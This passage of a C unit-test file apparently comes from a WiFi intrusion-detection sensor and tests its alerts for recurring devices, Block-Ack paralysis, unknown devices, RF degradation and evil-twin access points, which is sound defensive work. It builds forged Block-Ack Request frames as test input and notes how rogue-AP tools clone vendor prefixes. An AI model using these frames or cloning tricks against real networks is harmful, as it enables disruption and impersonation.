    d->first_seen = d->pass_ts[0];
    d->last_seen  = now;
    d->best_rssi  = -44;
}

static void test_recurring_transit_fires_at_threshold(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0x01};
    seed_transit(&s, mac, TRANSIT_RECUR_THRESH, time(NULL));
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_RECURRING_TRANSIT);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT(strstr(s.alerts[idx].detail, "02:aa:bb:cc:dd:01") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "circling") != NULL);
    ASSERT(strstr(s.alerts[idx].key, "transit:02:aa:bb:cc:dd:01") != NULL);
}

/* #183 item 2: the "device" circling is the sensor's own radio. Still
 * reported — demoted from WARN to LOW and tagged "self" — rather than
 * read as a stranger passing by repeatedly. */
static void test_recurring_transit_self_device_demoted_and_tagged(void) {
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0x24,0x41,0x8c,0x30,0x97,0xa1};
    ASSERT(ownership_self_add(mac));
    seed_transit(&s, mac, TRANSIT_RECUR_THRESH, time(NULL));
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_RECURRING_TRANSIT);
    ASSERT(idx >= 0);
    if (idx >= 0) {
        ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_LOW);
        ASSERT(strstr(s.alerts[idx].detail, "self") != NULL);
        /* A self address is not on the operator's roster. Seen red with
         * `rostered` asking ownership_is_own_device() and tested ahead
         * of `self` in the tag. */
        ASSERT(strstr(s.alerts[idx].detail, "rostered device") == NULL);
    }
    ownership_clear();
}

static int count_transit_alerts(const sloth_state_t *s) {
    int n = 0;
    for (int i = 0; i < s->alert_count; i++)
        if (s->alerts[i].type == ALERT_TYPE_RECURRING_TRANSIT) n++;
    return n;
}

/* #183, owner ruling 2a: a device on the operator's --known-mac roster
 * passing repeatedly is one step lower, WARN to LOW, and says "rostered
 * device". It is not the sensor, so it is never called "self": seen red
 * (tagged "self (the sensor's own radio)") with `self` asking
 * ownership_is_own_device(). */
static void test_recurring_transit_rostered_device_demoted_and_tagged(void) {
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0x24,0x41,0x8c,0x30,0x97,0xb1};
    ASSERT(ownership_add_known_mac("24:41:8c:30:97:b1"));
    seed_transit(&s, mac, TRANSIT_RECUR_THRESH, time(NULL));
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_RECURRING_TRANSIT);
    ASSERT(idx >= 0);
    if (idx >= 0) {
        ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_LOW);
        ASSERT(strstr(s.alerts[idx].detail, "rostered device") != NULL);
        ASSERT(strstr(s.alerts[idx].detail, "self") == NULL);
        ASSERT_STR(s.alerts[idx].key, "transit:24:41:8c:30:97:b1");
    }
    ownership_clear();
}

/* The roster names one device, not every device: with somebody else on
 * it, the same passes from an address nobody wrote down are WARN and
 * carry no tag. Seen red (LOW, tagged) with `rostered` set from
 * ownership_known_count() instead of the address's own lookup, and the
 * "self" absence with `self` set the same way. */
static void test_recurring_transit_unrostered_device_stays_warn(void) {
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0x02};
    ASSERT(ownership_add_known_mac("24:41:8c:30:97:b1"));
    seed_transit(&s, mac, TRANSIT_RECUR_THRESH, time(NULL));
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_RECURRING_TRANSIT);
    ASSERT(idx >= 0);
    if (idx >= 0) {
        ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
        ASSERT(strstr(s.alerts[idx].detail, "rostered device") == NULL);
        ASSERT(strstr(s.alerts[idx].detail, "self") == NULL);
    }
    ownership_clear();
}

/* An address on both rosters is the sensor's: "self" is the narrower
 * claim and wins, and the two tags never appear together. Seen red
 * ("rostered device", no "self") with the tag testing `rostered` first
 * and `rostered` no longer excluding a self address. */
static void test_recurring_transit_both_rosters_is_self(void) {
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0x24,0x41,0x8c,0x30,0x97,0xa1};
    ASSERT(ownership_self_add(mac));
    ASSERT(ownership_add_known_mac("24:41:8c:30:97:a1"));
    seed_transit(&s, mac, TRANSIT_RECUR_THRESH, time(NULL));
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_RECURRING_TRANSIT);
    ASSERT(idx >= 0);
    if (idx >= 0) {
        ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_LOW);
        ASSERT(strstr(s.alerts[idx].detail, "self") != NULL);
        ASSERT(strstr(s.alerts[idx].detail, "rostered device") == NULL);
    }
    ownership_clear();
}

/* The tag and the demotion are not part of the incident's identity: a
 * device evaluated untagged at WARN and then, once rostered, tagged at
 * LOW is the same key and the same incident, not a second one beside
 * the first. (A running sloth cannot gain a --known-mac entry; the
 * self roster can grow, and the engine path is the same.) Seen red
 * (two alerts) with the key built as "transit:<mac>:r" when rostered. */
static void test_recurring_transit_tag_does_not_split_the_incident(void) {
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0x24,0x41,0x8c,0x30,0x97,0xb1};
    seed_transit(&s, mac, TRANSIT_RECUR_THRESH, time(NULL));
    alerts_update(&s);
    ASSERT_EQ(count_transit_alerts(&s), 1);
    int idx = find_alert(&s, ALERT_TYPE_RECURRING_TRANSIT);
    ASSERT(idx >= 0);
    if (idx >= 0) ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);

    ASSERT(ownership_add_known_mac("24:41:8c:30:97:b1"));
    alerts_update(&s);
    ASSERT_EQ(count_transit_alerts(&s), 1);
    idx = find_alert(&s, ALERT_TYPE_RECURRING_TRANSIT);
    ASSERT(idx >= 0);
    if (idx >= 0) {
        ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_LOW);
        ASSERT_STR(s.alerts[idx].key, "transit:24:41:8c:30:97:b1");
        ASSERT_EQ((int)s.alerts[idx].evaluations, 2);
        ASSERT(strstr(s.alerts[idx].detail, "rostered device") != NULL);
    }
    ownership_clear();
}

/* ── Block-Ack paralysis — Bl0ck (#70) ─────────────────────
 *
 * No test drove rule_blockack_attack() through alerts_update() before
 * #183 item 2 touched it — tests/test_ctrl_frames.c's BAR tests stop at
 * bar_worst_offender(). Added here, baseline alongside the self case.
 *
 * Real time(NULL) for the BAR timestamps, not small literals: alerts_
 * update() reads the host wall clock for its own `now`, and
 * bar_worst_offender()'s 300s window is measured against that — unlike
 * pm_forge_observe()'s now_sec/now_usec, which stamp the frame pair's
 * own capture-relative proximity, not the wall-clock age the PM_FORGE
 * rule checks separately. */
static int build_bar_frame(uint8_t *f, const uint8_t ra[6],
                           const uint8_t ta[6], int tid, uint16_t ssn) {
    memset(f, 0, 20);
    f[0] = (uint8_t)((CTRL_SUB_BLOCKACK_REQ << 4) | (1 << 2));
    memcpy(f + 4,  ra, 6);
    memcpy(f + 10, ta, 6);
    uint16_t ctl = (uint16_t)(tid << 12);
    f[16] = (uint8_t)(ctl & 0xff);
    f[17] = (uint8_t)(ctl >> 8);
    uint16_t ssc = (uint16_t)(ssn << 4);
    f[18] = (uint8_t)(ssc & 0xff);
    f[19] = (uint8_t)(ssc >> 8);
    return 20;
}

static void test_blockack_attack_fires_warn_without_ownership(void) {
    alerts_clear(); ownership_clear(); ctrl_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t bssid[6] = {0x02,0x11,0x22,0x33,0x44,0x55};
    static const uint8_t sta[6]   = {0x02,0xaa,0xbb,0xcc,0xdd,0x01};
    time_t base = time(NULL);
    uint8_t f[20];
    ctrl_observe(f, build_bar_frame(f, bssid, sta, 3, 2000), 6, base);
    ctrl_observe(f, build_bar_frame(f, bssid, sta, 3,
                 (uint16_t)(2000 + BAR_SUSPICIOUS_JUMP + 1)), 6, base + 1);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_BLOCKACK_ATTACK);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ((int)s.alerts[i].sev, (int)ALERT_SEV_WARN);
        ASSERT(strstr(s.alerts[i].detail, "self") == NULL);
    }
    ctrl_clear(); ownership_clear();
}

/* #183 item 2: the station whose Block-Ack window is being paralysed
 * is the sensor's own radio. Demoted one step, WARN to LOW, tagged
 * "self" rather than read as an attack on a third party. */
static void test_blockack_attack_self_device_demoted_and_tagged(void) {
    alerts_clear(); ownership_clear(); ctrl_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t bssid[6] = {0x02,0x11,0x22,0x33,0x44,0x66};
    static const uint8_t sta[6]   = {0x24,0x41,0x8c,0x30,0x97,0xa1};
    ASSERT(ownership_self_add(sta));
    time_t base = time(NULL);
    uint8_t f[20];
    ctrl_observe(f, build_bar_frame(f, bssid, sta, 3, 3000), 6, base);
    ctrl_observe(f, build_bar_frame(f, bssid, sta, 3,
                 (uint16_t)(3000 + BAR_SUSPICIOUS_JUMP + 1)), 6, base + 1);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_BLOCKACK_ATTACK);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ((int)s.alerts[i].sev, (int)ALERT_SEV_LOW);
        ASSERT(strstr(s.alerts[i].detail, "self") != NULL);
    }
    ctrl_clear(); ownership_clear();
}

/* The station whose window is being paralysed is on the operator's
 * roster, not one of the sensor's interfaces: an attack on a device the
 * operator named stays WARN and is not called "self". Seen red with the
 * rule asking ownership_is_own_device(). Nor does the roster soften it
 * the way it does RECURRING_TRANSIT (#183 ruling 2a is that rule's
 * alone): seen red (LOW, "rostered device") with the transit rule's
 * roster demotion and tag copied into rule_blockack_attack(). */
static void test_blockack_attack_rostered_device_is_not_self(void) {
    alerts_clear(); ownership_clear(); ctrl_clear();
    sloth_state_t s; seed_state(&s);
    static const uint8_t bssid[6] = {0x02,0x11,0x22,0x33,0x44,0x77};
    static const uint8_t sta[6]   = {0x24,0x41,0x8c,0x30,0x97,0xb1};
    ASSERT(ownership_add_known_mac("24:41:8c:30:97:b1"));
    time_t base = time(NULL);
    uint8_t f[20];
    ctrl_observe(f, build_bar_frame(f, bssid, sta, 3, 1000), 6, base);
    ctrl_observe(f, build_bar_frame(f, bssid, sta, 3,
                 (uint16_t)(1000 + BAR_SUSPICIOUS_JUMP + 1)), 6, base + 1);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_BLOCKACK_ATTACK);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ((int)s.alerts[i].sev, (int)ALERT_SEV_WARN);
        ASSERT(strstr(s.alerts[i].detail, "self") == NULL);
        ASSERT(strstr(s.alerts[i].detail, "rostered device") == NULL);
    }
    ctrl_clear(); ownership_clear();
}

/* Two passes is a round trip — going somewhere and coming back is what
 * roads are for. The threshold has to mean something. */
static void test_two_passes_do_not_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0x01};
    seed_transit(&s, mac, TRANSIT_RECUR_THRESH - 1, time(NULL));
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_RECURRING_TRANSIT), -1);
}

/* Passes that have aged out of the window do not count toward the
 * threshold, so yesterday's traffic cannot trip today's alert. */
static void test_stale_passes_do_not_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    time_t now = time(NULL);
    transit_device_t *d = &s.transits[s.transit_count++];
    memset(d, 0, sizeof(*d));
    d->mac[0] = 0x02;
    for (int i = 0; i < 5; i++)
        d->pass_ts[d->pass_n++] = now - TRANSIT_WINDOW_SECS - 3600 - i;
    d->last_seen = now;
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_RECURRING_TRANSIT), -1);
}

static void test_no_transits_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_RECURRING_TRANSIT), -1);
}


/* ── unknown device on a designated network (#55) ────────── */

/* The payoff from combining the roster with #52's designation. Neither
 * half alone is actionable; together they say "someone I do not
 * recognise is on my client's WiFi". */
static void test_unknown_device_on_my_network_fires(void) {
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CorpWiFi");
    ownership_add_known_mac("02:00:00:00:00:01");
    sloth_state_t s; seed_state(&s);
    uint8_t stranger[6] = {0x02,0x00,0x00,0x00,0x00,0x99};
    uint8_t bssid[6]    = {0xaa,0xbb,0xcc,0x00,0x00,0x01};
    add_assoc_entry(&s, stranger, bssid, "CorpWiFi");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_UNKNOWN_DEVICE);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT(strstr(s.alerts[idx].detail, "02:00:00:00:00:99") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "CorpWiFi") != NULL);
    ownership_clear();
}

static void test_rostered_device_does_not_fire(void) {
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CorpWiFi");
    ownership_add_known_mac("02:00:00:00:00:01");
    sloth_state_t s; seed_state(&s);
    uint8_t known[6] = {0x02,0x00,0x00,0x00,0x00,0x01};
    uint8_t bssid[6] = {0xaa,0xbb,0xcc,0x00,0x00,0x01};
    add_assoc_entry(&s, known, bssid, "CorpWiFi");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_UNKNOWN_DEVICE), -1);
    ownership_clear();
}

/* A stranger on somebody else's network is not the operator's problem
 * — that is most of a busy RF scene. */
static void test_unknown_device_on_foreign_network_no_fire(void) {
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CorpWiFi");
    ownership_add_known_mac("02:00:00:00:00:01");
    sloth_state_t s; seed_state(&s);
    uint8_t stranger[6] = {0x02,0x00,0x00,0x00,0x00,0x99};
    uint8_t foreign[6]  = {0x99,0x88,0x77,0x66,0x55,0x44};
    add_assoc_entry(&s, stranger, foreign, "Cafe-Net");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_UNKNOWN_DEVICE), -1);
    ownership_clear();
}

/* BSSID designation alone is enough — an operator who listed BSSIDs
 * rather than SSIDs still gets the alert. */
static void test_unknown_device_matches_by_designated_bssid(void) {
    alerts_clear(); ownership_clear();
    ownership_add_bssid("aa:bb:cc:00:00:01");
    ownership_add_known_mac("02:00:00:00:00:01");
    sloth_state_t s; seed_state(&s);
    uint8_t stranger[6] = {0x02,0x00,0x00,0x00,0x00,0x99};
    uint8_t bssid[6]    = {0xaa,0xbb,0xcc,0x00,0x00,0x01};
    add_assoc_entry(&s, stranger, bssid, "");
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_UNKNOWN_DEVICE) >= 0);
    ownership_clear();
}

/* Both inputs are required. A roster with no designation, or a
 * designation with no roster, must be completely inert — otherwise the
 * rule would fire on every device at a site where the operator supplied
 * only half the context. */
static void test_roster_without_designation_is_inert(void) {
    alerts_clear(); ownership_clear();
    ownership_add_known_mac("02:00:00:00:00:01");
    sloth_state_t s; seed_state(&s);
    uint8_t stranger[6] = {0x02,0x00,0x00,0x00,0x00,0x99};
    uint8_t bssid[6]    = {0xaa,0xbb,0xcc,0x00,0x00,0x01};
    add_assoc_entry(&s, stranger, bssid, "CorpWiFi");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_UNKNOWN_DEVICE), -1);
    ownership_clear();
}

static void test_designation_without_roster_is_inert(void) {
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CorpWiFi");
    sloth_state_t s; seed_state(&s);
    uint8_t stranger[6] = {0x02,0x00,0x00,0x00,0x00,0x99};
    uint8_t bssid[6]    = {0xaa,0xbb,0xcc,0x00,0x00,0x01};
    add_assoc_entry(&s, stranger, bssid, "CorpWiFi");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_UNKNOWN_DEVICE), -1);
    ownership_clear();
}

/* The sensor is on the network it is watching, and "unknown device on
 * my network" must not name the host running the detector (#183). The
 * roster the operator supplied is still what switches the rule on, so
 * this case needs one. */
static void test_unknown_device_self_iface_no_fire(void) {
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CeilingCatHD");
    ownership_add_known_mac("02:00:00:00:00:01");
    sloth_state_t s; seed_state(&s);
    uint8_t own[6]   = {0x24,0x41,0x8c,0x30,0x97,0xa1};
    uint8_t bssid[6] = {0x28,0x25,0x5f,0x19,0x0e,0x18};
    recon_self_iface(&s, own, "wlan0", IFACE_MODE_WIFI);
    add_assoc_entry(&s, own, bssid, "CeilingCatHD");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_UNKNOWN_DEVICE), -1);
    /* Still an identity check: a stranger on the same network is
     * reported, so the roster has not silenced the rule. */
    uint8_t stranger[6] = {0x02,0x00,0x00,0x00,0x00,0x99};
    add_assoc_entry(&s, stranger, bssid, "CeilingCatHD");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_UNKNOWN_DEVICE);
    ASSERT(idx >= 0);
    if (idx >= 0)
        ASSERT(strstr(s.alerts[idx].detail, "02:00:00:00:00:99") != NULL);
    ownership_clear();
}

/* Neither configured — the default for every existing deployment. */
static void test_unconfigured_is_inert(void) {
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t stranger[6] = {0x02,0x00,0x00,0x00,0x00,0x99};
    uint8_t bssid[6]    = {0xaa,0xbb,0xcc,0x00,0x00,0x01};
    add_assoc_entry(&s, stranger, bssid, "CorpWiFi");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_UNKNOWN_DEVICE), -1);
}

/* The detail flags a randomised MAC so the operator knows why the
 * address may not match anything they rostered. */
static void test_unknown_device_notes_randomised_mac(void) {
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CorpWiFi");
    ownership_add_known_mac("02:00:00:00:00:01");
    sloth_state_t s; seed_state(&s);
    uint8_t stranger[6] = {0x02,0x00,0x00,0x00,0x00,0x99};
    uint8_t bssid[6]    = {0xaa,0xbb,0xcc,0x00,0x00,0x01};
    add_assoc_entry(&s, stranger, bssid, "CorpWiFi");
    s.assocs[0].sta_random = 1;
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_UNKNOWN_DEVICE);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "randomised") != NULL);
    ownership_clear();
}


/* ── channel RF degradation (roadmap B3) ────────────────── */

static void seed_channel(sloth_state_t *s, int ch, int retry_pct,
                         int badfcs_pct, uint32_t frames) {
    channel_summary_t *c = &s->channels[s->channel_count++];
    memset(c, 0, sizeof(*c));
    c->channel    = ch;
    c->retry_pct  = retry_pct;
    c->badfcs_pct = badfcs_pct;
    c->frames     = frames;
}

static void test_rf_degraded_fires_at_threshold(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_channel(&s, 6, RF_RETRY_DEGRADED_PCT, 12, 900);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_RF_DEGRADED);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT(strstr(s.alerts[idx].detail, "ch 6") != NULL);
    ASSERT(strstr(s.alerts[idx].key, "rfdegraded:6") != NULL);
}

static void test_rf_degraded_below_threshold_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_channel(&s, 6, RF_RETRY_DEGRADED_PCT - 1, 2, 900);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_RF_DEGRADED), -1);
}

/* -1 is "not enough frames to say" and must never be read as a ratio.
 * Treating it as a number would make every quiet channel alert. */
static void test_rf_degraded_unknown_ratio_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_channel(&s, 6, -1, -1, 3);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_RF_DEGRADED), -1);
}

/* Each channel is judged on its own. */
static void test_rf_degraded_is_per_channel(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_channel(&s, 1,  90, 30, 900);
    seed_channel(&s, 11,  3,  0, 900);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_RF_DEGRADED);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "ch 1") != NULL);
    int n = 0;
    for (int i = 0; i < s.alert_count; i++)
        if (s.alerts[i].type == ALERT_TYPE_RF_DEGRADED) n++;
    ASSERT_EQ(n, 1);
}

static void test_rf_degraded_no_channels_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_RF_DEGRADED), -1);
}

/* Same SSID + same cipher + SAME OUI and nothing else — legit multi-AP
 * enterprise / mesh deployment from one vendor. Must not fire.
 *
 * The reason changed with #89 and the distinction matters. This is not
 * "matching OUIs vouch for the pair" — a clone copies an OUI in one
 * line of config, so nothing is being trusted here. It is that the pair
 * carries *no positive impersonation evidence at all*, and a detector
 * with no evidence has nothing to report. Add any positive signal and
 * the same pair fires; see the test below. */
static void test_evil_twin_same_cipher_same_oui_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = {0xa8,0xbb,0xcc,0x00,0x00,0x01};
    uint8_t b[6] = {0xa8,0xbb,0xcc,0x00,0x00,0x02};
    add_beacon(&s, "Office", a, "WPA2");
    add_beacon(&s, "Office", b, "WPA2");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN), -1);
}

/* ── #89: the same-OUI clone is no longer invisible ─────────────
 *
 * The headline hole. `rule_evil_twin`'s same-security branch used to
 * `continue` on a matching OUI, so an attacker who set its BSSID's
 * first three bytes to the target's vendor prefix — a one-line config
 * change on every rogue-AP tool that ships — was skipped before any
 * other evidence was looked at. Differing vendor-IE fingerprints on a
 * same-OUI pair is a firmware-level contradiction and now fires.
 *
 * At WARN since #188, where it used to be CRIT at 20 %: a soft signal
 * needs TWIN_CRIT_MIN_CONF to be critical, and a mismatch the same-OUI
 * deduction has already discounted does not have it. What #89 fixed is
 * that the pair is reported at all, and that still holds. Mutation
 * (2026-11-11): with the confidence gate in rule_evil_twin removed the
 * severity assertion below went red (CRIT). */
static void test_evil_twin_same_oui_clone_with_ie_mismatch_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t real[6]  = {0xa8,0xbb,0xcc,0x00,0x00,0x01};
    uint8_t clone[6] = {0xa8,0xbb,0xcc,0x99,0x99,0x99};  /* copied OUI */
    add_beacon(&s, "Office", real,  "WPA2");
    add_beacon(&s, "Office", clone, "WPA2");
    s.beacon_aps[0].fp.vendor_ies_hash = 0x1111u;
    s.beacon_aps[1].fp.vendor_ies_hash = 0x2222u;
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT(s.alerts[idx].confidence < TWIN_CRIT_MIN_CONF);
    /* Positive evidence minus the same-OUI context deduction. */
    ASSERT_EQ(s.alerts[idx].confidence, TWIN_W_IE_HASH - TWIN_C_SAME_OUI);
}

/* An attacker-tool OUI cannot hide behind a same-vendor pairing either.
 * (Hak5 prefix on both halves: same OUI, hard signal present.) */
static void test_evil_twin_same_oui_attacker_tool_fires_crit(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t one[6] = {0x00,0x13,0x37,0x00,0x00,0x01};   /* Hak5 OUI */
    uint8_t two[6] = {0x00,0x13,0x37,0x00,0x00,0x02};
    add_beacon(&s, "Office", one, "WPA2");
    add_beacon(&s, "Office", two, "WPA2");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
}

/* ── #89: severity and confidence are separate numbers ──────────
 *
 * Two pairs, both CRIT, different confidence; and a WARN whose
 * confidence exceeds one of the CRITs. If severity and confidence were
 * the same axis this could not hold. Severity is how bad the finding is
 * if true; confidence is how likely it is to be true. */
static void test_evil_twin_confidence_is_independent_of_severity(void) {
    /* CRIT on a hard signal, no deductions — high confidence. */
    alerts_clear();
    /* static: three ~2.8 MB states in one frame sat within 40 KB of the
     * 8 MB main-thread stack, and alert_t's location stamp (2026-10-27)
     * tipped it over. seed_state() zeroes each before use. */
    static sloth_state_t s; seed_state(&s);
    uint8_t legit[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t hak5[6]  = {0x00,0x13,0x37,0x44,0x55,0x66};
    add_beacon(&s, "Net", legit, "WPA2");
    add_beacon(&s, "Net", hak5,  "WPA2");
    alerts_update(&s);
    int hi = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(hi >= 0);
    ASSERT_EQ((int)s.alerts[hi].sev, (int)ALERT_SEV_CRIT);
    int crit_conf = s.alerts[hi].confidence;

    /* CRIT on the same hard signal with every deduction against it —
     * same severity, much lower confidence. (Until #188 this half was a
     * soft-signal CRIT at 20 %; those are WARN now, so the low-
     * confidence CRIT has to be a hard one, which the gate exempts.) */
    alerts_clear();
    static sloth_state_t t; seed_state(&t);
    uint8_t p[6] = {0x00,0x13,0x37,0x00,0x00,0x01};   /* Hak5, both */
    uint8_t q[6] = {0x00,0x13,0x37,0x00,0x00,0x02};
    add_beacon(&t, "Net", p, "WPA2");
    add_beacon(&t, "Net", q, "WPA2");
    add_neighbor(&t, p, q);
    add_neighbor(&t, q, p);
    alerts_update(&t);
    int lo = find_alert(&t, ALERT_TYPE_EVIL_TWIN);
    ASSERT(lo >= 0);
    ASSERT_EQ((int)t.alerts[lo].sev, (int)ALERT_SEV_CRIT);
    ASSERT_GT(crit_conf, t.alerts[lo].confidence);

    /* And the axes genuinely cross: a WARN that is *more likely true*
     * than that CRIT is. Cross-vendor with contradicting vendor IEs
     * earns positive evidence the mutual 802.11k claim cannot wholly
     * cancel, and the claim demotes the severity to WARN without
     * dragging confidence below the CRIT above. A single ranked scale
     * could not represent this pair of findings. */
    alerts_clear();
    static sloth_state_t u; seed_state(&u);
    uint8_t x[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t y[6] = {0x11,0x22,0x33,0x44,0x55,0x66};
    add_beacon(&u, "Net", x, "WPA2");
    add_beacon(&u, "Net", y, "WPA2");
    u.beacon_aps[0].fp.vendor_ies_hash = 0x1111u;
    u.beacon_aps[1].fp.vendor_ies_hash = 0x2222u;
    add_neighbor(&u, x, y);
    add_neighbor(&u, y, x);
    alerts_update(&u);
    int w = find_alert(&u, ALERT_TYPE_EVIL_TWIN);
    ASSERT(w >= 0);
    ASSERT_EQ((int)u.alerts[w].sev, (int)ALERT_SEV_WARN);
    ASSERT_GT(u.alerts[w].confidence, t.alerts[lo].confidence);
}

/* Every twin finding reports a confidence, it is always inside the
 * clamp, and it never claims certainty. The detail says "suspected"
 * because that is what an uncorroborated RF observation is. */
static void test_evil_twin_reports_suspected_with_clamped_confidence(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t b[6] = {0x11,0x22,0x33,0x44,0x55,0x66};
    add_beacon(&s, "Cafe-Net", a, "WPA2");
    add_beacon(&s, "Cafe-Net", b, "WPA2");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT(s.alerts[idx].confidence >= TWIN_CONF_MIN);
    ASSERT(s.alerts[idx].confidence <= TWIN_CONF_MAX);
    ASSERT(strstr(s.alerts[idx].detail, "suspected") != NULL);
}

/* Deductions cannot drive confidence to zero — a finding with the floor
 * confidence is still a finding the operator can see. */
static void test_evil_twin_confidence_floors_not_zeroes(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t router[6]   = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t extender[6] = {0x11,0x22,0x33,0x44,0x55,0x66};
    add_beacon(&s, "CorpWiFi", router,   "WPA2");
    add_beacon(&s, "CorpWiFi", extender, "WPA2");
    add_neighbor(&s, router,   extender);
    add_neighbor(&s, extender, router);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);    /* diff-OUI 20 - claim 30 would be negative */
    ASSERT_EQ(s.alerts[idx].confidence, TWIN_CONF_MIN);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
}

/* The weak/strong branch reports confidence too, and an OPEN clone of a
 * protected SSID is the highest-confidence shape there is — no vendor
 * diversity explains it. Open-network impersonation, from the issue's
 * regression list. */
static void test_evil_twin_open_impersonation_high_confidence(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t strong[6]  = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t open_ap[6] = {0x11,0x22,0x33,0x44,0x55,0x66};
    add_beacon(&s, "CorpWiFi", open_ap, "OPEN");
